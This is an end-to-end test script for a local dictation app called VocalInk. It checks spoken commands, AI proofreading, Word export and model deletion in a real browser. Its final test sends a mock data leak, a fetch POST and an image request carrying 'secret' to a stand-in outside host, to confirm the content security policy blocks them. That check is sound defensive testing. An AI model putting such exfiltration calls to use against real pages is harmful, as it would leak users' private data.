#!/usr/bin/env python3
"""The real page against the real server: nothing is faked. A fake microphone
plays speech made with espeak-ng, a real local model writes it down, and the
page has to show what was meant. Needs Python Playwright (with Chromium), a
built target/release/vocalink, and for the dictation parts espeak-ng and a
speech model in VOCALINK_MODELS (only read).

    python tests/e2e/run.py

Exit: 0 passed, 1 failed, 77 passed but the dictation parts were skipped."""

import array, json, os, re, shutil, subprocess, sys, tempfile, time, traceback, urllib.request, wave
from pathlib import Path

from playwright.sync_api import sync_playwright

ROOT = Path(__file__).resolve().parent.parent.parent
BINARY = ROOT / "target" / "release" / "vocalink"
MODELS = Path(os.environ.get("VOCALINK_MODELS", Path(__file__).resolve().parents[2] / "data/models"))
# The first one found is used: these wrote the synthetic voice down well, in this order.
PREFERRED = ["cohere-transcribe-2.0", "whisper-large-v3-turbo", "nemotron-3.5", "whisper-small"]


def specs(purpose):
    """The program's own list: id -> (file, size). Models in several parts are left out."""
    listed = json.loads(subprocess.run([BINARY, "models"], capture_output=True, text=True, check=True).stdout)
    return {m["id"]: (m["files"][0]["name"], m["files"][0]["bytes"]) for m in listed
            if m["purpose"] == purpose and len(m["files"]) == 1}


CATALOG = specs("speech")
ASSISTANTS = specs("assistant")
LOCAL = re.compile(r"^(https?://(localhost|127\.0\.0\.1)(:\d+)?/|data:|blob:)")
failed = []


def check(name, ok, extra=""):
    print(("PASS " if ok else "FAIL ") + name + ("" if ok else f"  [{extra}]"), flush=True)
    if not ok:
        failed.append(name)


def speak(path, text, voice="en", speed=130):
    """`text` as a 16 kHz WAV, with silence around it: the microphone repeats it."""
    raw = path.with_suffix(".raw.wav")
    subprocess.run(["espeak-ng", "-v", voice, "-s", str(speed), "-w", raw, text], check=True)
    with wave.open(str(raw)) as r:
        rate, data = r.getframerate(), array.array("h", r.readframes(r.getnframes()))
    n = int(len(data) * 16000 / rate)
    resampled = array.array("h", (data[min(int(i * rate / 16000), len(data) - 1)] for i in range(n)))
    with wave.open(str(path), "wb") as w:
        w.setnchannels(1)
        w.setsampwidth(2)
        w.setframerate(16000)
        silence = array.array("h", bytes(2 * 16000))
        w.writeframes((silence + resampled + silence * 8).tobytes())


def present(spec):
    file, size = spec
    return (MODELS / file).is_file() and (MODELS / file).stat().st_size == size


def link(tmp, spec):
    os.symlink((MODELS / spec[0]).resolve(), tmp / "models" / spec[0])


def start_server(tmp):
    for port in range(8821, 8830):
        with open(tmp / "server.log", "w") as log:
            server = subprocess.Popen(
                [BINARY, "--browser", "--no-open", "--port", str(port), "--data", tmp / "data", "--models", tmp / "models"],
                stdout=log, stderr=subprocess.STDOUT, env={**os.environ, "HOME": str(tmp)})
        for _ in range(150):
            # Only our own server counts: its first line says it has the port.
            if (tmp / "server.log").read_text().startswith("VocalInk: http"):
                return server, port
            if server.poll() is not None:
                break
            time.sleep(0.1)
        server.kill()
        server.wait()
    raise SystemExit("FAIL no server on ports 8821-8829:\n" + (tmp / "server.log").read_text())


class Page:
    def __init__(self, pg, tmp):
        self.pg, self.tmp = pg, tmp

    def wait(self, expr, timeout=20):
        end = time.time() + timeout
        while not self.pg.evaluate(expr):
            if time.time() > end:
                raise TimeoutError(expr)
            self.pg.wait_for_timeout(100)

    def new_doc(self, title="Test"):
        self.pg.evaluate("title => app.docs.create({ title })", title)
        self.pg.evaluate("app.editor.focus()")

    def load(self):
        self.pg.goto(self.pg.url)
        self.wait("document.body.dataset.ready === '1'")

    def through_word(self):
        """Exports the document as Word and opens that file as a new one."""
        self.wait("app.docs.stored")
        with self.pg.expect_response(lambda r: "/export?" in r.url) as answer:
            self.pg.evaluate("app.run('export', { format: 'docx' })")
        old = self.pg.evaluate("app.docs.current.id")
        self.pg.set_input_files("#file", str(self.tmp / answer.value.json()["path"]))
        self.wait(f"app.docs.current.id !== '{old}'")

    def paragraphs(self):
        return self.pg.evaluate("app.editor.blocks().map(b => b.runs.map(r => r.text).join(''))")

    def dictate(self, sentence, voice="en", speed=130):
        """Plays the sentence into the microphone and returns what the server answered."""
        speak(self.tmp / "mic.wav", sentence, voice, speed)
        # Off as soon as the sentence is cut and on its way to be stored: the
        # microphone says it again and again, and a slow computer needs longer
        # than that for the rest.
        sent, replies = [], []
        asked = lambda r: r.method == "POST" and r.url.endswith("/recordings") and sent.append(r)
        listen = lambda r: "/api/transcribe?" in r.url and replies.append(r)
        self.pg.on("request", asked)
        self.pg.on("response", listen)
        self.pg.evaluate("app.run('toggle_dictation')")
        self.wait("app.dictation.on")
        end = time.time() + 180
        while not sent:
            if time.time() > end:
                raise TimeoutError("no passage for " + sentence)
            self.pg.wait_for_timeout(100)
        self.pg.evaluate("app.run('toggle_dictation')")
        self.wait("!app.dictation.on && !app.dictation.busy", 180)
        self.pg.remove_listener("request", asked)
        self.pg.remove_listener("response", listen)
        answers = [r.json() for r in replies]
        print(f"     said {sentence!r} -> {[a.get('action') or a.get('text') for a in answers]}", flush=True)
        return answers


def test_quote(p):
    p.new_doc()
    p.dictate("begin quote it was a nightmare end quote")
    text = "\n".join(p.paragraphs())
    check("a quotation is shown quoted", re.search(r"“[^”]*it was a nightmare[^”]*”", text, re.I), repr(text))
    check("without the command words", not re.search(r"\b(begin|end|quote)\b", text, re.I), repr(text))


def test_new_paragraph(p):
    # Said after a pause, as its own passage. In the middle of a sentence,
    # without a command model, the rules may keep it as words on purpose.
    p.new_doc()
    p.dictate("the night was long")
    p.dictate("new paragraph")
    p.dictate("the morning was cold")
    got = p.paragraphs()
    check("'new paragraph' starts one", len(got) == 2 and "long" in got[0] and "cold" in got[1].lower(), got)
    check("and is not written", "paragraph" not in " ".join(got).lower(), got)
    # Stored words need their recordings only for the time the user has chosen.
    folder = p.tmp / "data" / "audio" / p.pg.evaluate("app.docs.current.id")
    kept = lambda: sorted(f.name for f in folder.glob("*.wav"))
    end = time.time() + 10
    while time.time() < end and not all(n.endswith(".done.wav") for n in kept()):
        p.pg.wait_for_timeout(100)
    check("the recordings are marked as dealt with", kept() and all(n.endswith(".done.wav") for n in kept()), kept())


def test_comma(p):
    p.new_doc()
    p.dictate("we came home comma and we went to bed")
    text = " ".join(p.paragraphs())
    check("'comma' becomes a comma", re.search(r"home, and", text, re.I) and "comma" not in text.lower(), repr(text))


def test_scratch_that(p):
    p.new_doc()
    p.pg.keyboard.type("Keep this. ")
    before = p.paragraphs()
    p.dictate("the morning was cold")
    check("a passage arrives", "cold" in " ".join(p.paragraphs()).lower(), p.paragraphs())
    # This voice and speed: the default one is heard as "scratch not".
    answers = p.dictate("scratch that", "en-us", 120)
    check("'scratch that' is understood", answers[0]["action"] == "undo", answers)
    check("and takes the passage back", p.paragraphs() == before, p.paragraphs())


def test_instruction(p):
    """What the program is for: said, understood by the real model, done, undone."""
    p.new_doc()
    p.pg.keyboard.type("The night was long. The wind was cold. Nobody came home.")
    before = p.paragraphs()
    p.dictate("remove the last two sentences")
    check("an instruction is carried out", p.paragraphs() == ["The night was long."], p.paragraphs())
    p.pg.evaluate("app.run('undo')")
    check("and undone in one step", p.paragraphs() == before, p.paragraphs())
    # Not one of the fixed phrases: only the model can know it.
    p.dictate("make the first sentence bold please")
    bold = p.pg.evaluate("app.editor.blocks().flatMap(b => b.runs).filter(r => r.b).map(r => r.text).join('')")
    check("the assistant understands other words", bold.strip() == "The night was long.", bold)
    p.new_doc()
    p.dictate("he told her to remove the last two sentences from the letter")
    text = " ".join(p.paragraphs())
    check("the story is written, not carried out", re.search(r"remove the last two sentences", text, re.I), repr(text))


# Big enough to be trusted with a text: the smaller ones miss too much.
EDITORS = ["gemma-4-e4b", "qwen3.5-4b"]
# Each with five mistakes in all, and how each is written when mended.
MISTAKES = ["Yesterday we recieved the letter from the bank.", "She do not likes the cold weather in winter.",
            "The childrens were playing in there garden."]
MENDED = ["received", "does not like", "children were", "their garden"]


def test_editing(p):
    """AI Editing with a real model: a mistake is offered, taken, and given back."""
    p.pg.evaluate("blocks => app.docs.create({ title: 'Mistakes', blocks })",
                  [{"style": "p", "runs": [{"text": text}]} for text in MISTAKES])
    # 25 s on a laptop; the computers of GitHub have a third of its speed.
    limit = 60 * max(1, 16 / os.cpu_count())
    began = time.time()
    p.pg.click("#formatbar [data-action=edit_with_ai]")
    p.pg.select_option("#editing-ruleset", "proofreading")
    p.pg.check("dialog[open] input[value=careful]")
    p.pg.locator("dialog[open]").get_by_role("button", name="Suggest changes").click()
    p.wait("document.querySelector('.changes-status')?.textContent.startsWith('Finished')", limit)
    took = time.time() - began
    offered = p.pg.locator("#changes li button.what").all_inner_texts()
    print(f"     offered in {took:.0f} s: {[' '.join(o.split()) for o in offered]}", flush=True)
    check("at least one mistake is offered", offered, p.pg.inner_text("#changes"))
    check("in reasonable time", took < limit, took)
    check("nothing changes before it is accepted", p.paragraphs() == MISTAKES, p.paragraphs())
    p.pg.locator("#changes li button", has_text="Accept").first.click()
    after = p.paragraphs()
    check("accepting it mends the text", after != MISTAKES and any(word in " ".join(after) for word in MENDED), after)
    p.pg.evaluate("app.run('undo')")
    check("and Undo brings it back", p.paragraphs() == MISTAKES, p.paragraphs())
    p.pg.evaluate("void app.editing.stop()")
    p.pg.locator("dialog[open]").get_by_role("button", name="Stop and remove").click()
    p.wait("document.querySelector('#changes').hidden")


def test_word_round_trip(p, spoken):
    if not spoken:
        p.new_doc("Quotes")
        p.pg.keyboard.type("“It was a nightmare,” she said.")
    else:
        p.new_doc("Quotes")
        p.dictate("begin quote it was a nightmare end quote")
    written = p.paragraphs()
    p.through_word()
    check("saved as Word and opened again, the quotes are kept",
          p.paragraphs() == written and "“" in written[0] and "”" in written[0], [written, p.paragraphs()])


def test_final_line_break(p):
    p.new_doc("Breaks")
    p.pg.keyboard.type("One.")
    p.pg.keyboard.press("Shift+Enter")
    p.pg.keyboard.press("Enter")
    p.pg.keyboard.type("Two.")
    p.wait("app.docs.stored")
    p.load()
    check("a final line break is saved once", p.paragraphs() == ["One.\n", "Two."], p.paragraphs())
    p.through_word()
    check("and once in the Word file", p.paragraphs() == ["One.\n", "Two."], p.paragraphs())


def test_delete_model(p):
    # A file of the right size counts as downloaded; it takes no space.
    file, size = CATALOG["whisper-large-v3"]
    path = p.tmp / "models" / file
    with open(path, "wb") as f:
        f.truncate(size)
    p.load()
    p.pg.evaluate("app.run('models')")
    p.pg.click('dialog[open] [data-id="whisper-large-v3"] >> text=Delete')
    p.pg.locator("dialog[open]").last.locator("button", has_text="Delete").last.click()
    p.wait("!app.engines.speech.some(m => m.id === 'whisper-large-v3' && m.downloaded)")
    check("deleting a model in Settings removes its file", not path.exists(), path)


def test_policy(p):
    result = p.pg.evaluate("""async () => {
        const blocked = [];
        document.addEventListener("securitypolicyviolation", e => blocked.push(e.violatedDirective + " " + e.blockedURI));
        const fetched = await fetch("https://example.invalid/leak", {mode: "no-cors", method: "POST", body: "secret"})
            .then(() => true, () => false);
        const loaded = await new Promise(done => {
            const image = new Image();
            image.onload = () => done(true);
            image.onerror = () => done(false);
            image.src = "https://example.invalid/leak.png?text=secret";
        });
        await new Promise(done => setTimeout(done, 300));
        return {fetched, loaded, blocked};
    }""")
    blocked = " | ".join(result["blocked"])
    # There is no connect-src of its own, so default-src is what applies to fetch.
    check("the policy blocks a fetch to outside",
          not result["fetched"] and re.search(r"(connect|default)-src https://example\.invalid", blocked), result)
    check("the policy blocks an image to outside", not result["loaded"] and "img-src https://example.invalid" in blocked, result)


def main():
    if not BINARY.exists():
        raise SystemExit(f"FAIL build first: {BINARY} is missing")
    wanted = os.environ.get("VOCALINK_E2E_MODEL")
    model = next((id for id in ([wanted] if wanted else PREFERRED) if present(CATALOG[id])), None)
    why = "espeak-ng is missing" if not shutil.which("espeak-ng") else None if model else f"no speech model in {MODELS}"
    judge = None
    tmp = Path(tempfile.mkdtemp(prefix="vocalink-e2e-"))
    (tmp / "models").mkdir()
    if not why:
        link(tmp, CATALOG[model])
        # The page uses the assistant by itself when its model is there.
        judge = next((id for id in ASSISTANTS if present(ASSISTANTS[id])), None)
        if judge:
            link(tmp, ASSISTANTS[judge])
        print(f"speech model: {model}, assistant: {judge or 'none, fixed phrases only'}")
        speak(tmp / "mic.wav", "one")
    server, port = start_server(tmp)
    outside, errors = [], []
    try:
        with sync_playwright() as pw:
            args = ["--use-fake-device-for-media-stream", "--use-fake-ui-for-media-stream",
                    # The browser itself can look up no name but this computer.
                    "--host-resolver-rules=MAP * ~NOTFOUND, EXCLUDE 127.0.0.1"]
            if not why:
                args.append(f"--use-file-for-fake-audio-capture={tmp / 'mic.wav'}")
            browser = pw.chromium.launch(args=args)
            context = browser.new_context(viewport={"width": 1280, "height": 900})
            context.grant_permissions(["microphone"])
            # Not a fake of any route of ours: only stops what would leave.
            context.route(lambda url: not LOCAL.match(url), lambda route: (outside.append(route.request.url), route.abort()))
            pg = context.new_page()
            pg.on("request", lambda r: LOCAL.match(r.url) or outside.append(r.url))
            pg.on("pageerror", lambda e: errors.append(str(e)))
            key = (tmp / "data" / "session").read_text()
            pg.goto(f"http://127.0.0.1:{port}/?k={key}")
            p = Page(pg, tmp)
            p.wait("document.body.dataset.ready === '1'")
            # Nothing is asked about the language or models here.
            p.pg.evaluate("app.changeSettings({ setup_done: true })")
            p.load()
            tests = [] if why else [test_quote, test_new_paragraph, test_comma, test_scratch_that]
            tests += [test_instruction] if judge else []
            tests += [test_editing] if judge in EDITORS else []
            tests += [lambda p: test_word_round_trip(p, not why), test_final_line_break, test_delete_model]
            for test in tests:
                try:
                    test(p)
                except Exception as e:
                    check(f"{test.__name__} finished", False, f"{type(e).__name__}: {e}")
                    traceback.print_exc()
                    p.load()
            check("no script errors", not errors, errors)
            check("the page asked nothing outside this computer", not outside, outside)
            # Last, as it tries to reach out on purpose.
            test_policy(p)
            browser.close()
    finally:
        server.kill()
        server.wait()
        shutil.rmtree(tmp, ignore_errors=True)
    print(f"\n{len(failed)} failed" + ("" if not failed else ": " + "; ".join(failed)))
    if why:
        print(f"SKIPPED the dictation tests: {why}")
    sys.exit(1 if failed else 77 if why else 0)


if __name__ == "__main__":
    main()
